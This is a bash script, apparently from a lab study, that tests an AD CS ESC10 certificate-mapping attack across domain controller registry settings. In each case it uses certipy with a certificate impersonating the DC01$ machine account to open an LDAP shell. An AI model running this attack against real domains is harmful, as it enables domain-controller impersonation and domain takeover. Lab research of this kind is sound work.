#!/usr/bin/env bash
# 4bc/27b-esc10-grid.sh - row 27 part A, redone after restoring alice's UPN.
# Same certificate (SAN UPN DC01$@lab.local, no SID extension); Schannel binds.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/27-esc10"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"
kali "cd /tmp/r3/4bc && rm -f cell-* grid-*.txt"
run_cell() {
  local scbe="$1" cmm="$2" lbl="$3"
  set_dc "$scbe" "$cmm" "27b-$lbl" >/dev/null 2>&1
  kali "cd /tmp/r3/4bc && rm -f cell.ccache; printf 'whoami\n' | KRB5CCNAME=/tmp/r3/4bc/cell.ccache timeout 120 certipy auth -pfx c2.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > grid-$lbl.txt 2>&1; echo RC=\$? >> grid-$lbl.txt"
  pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
  printf '%-16s %s\n' "$lbl" "$(grep -aE "Authenticated to|did not return an identity|error|Error|RC=" "$OUT/kali/grid-$lbl.txt" | tr '\n' ' ' | cut -c1-150)"
}
run_cell 2 0x18 scbe2-cmm18
run_cell 2 0x1F scbe2-cmm1f
run_cell 1 0x18 scbe1-cmm18
run_cell 1 0x4  scbe1-cmm4
run_cell 1 0x1F scbe1-cmm1f
run_cell 0 0x1F scbe0-cmm1f
run_cell absent 0x1F absent-cmm1f
run_cell absent 0x18 absent-cmm18
set_dc 2 0x18 "27b-restore" >/dev/null 2>&1
grep -a "after_scbe\|after_cmm" "$OUT/state-dc-27b-restore.txt" 2>/dev/null
log "GRID_DONE"
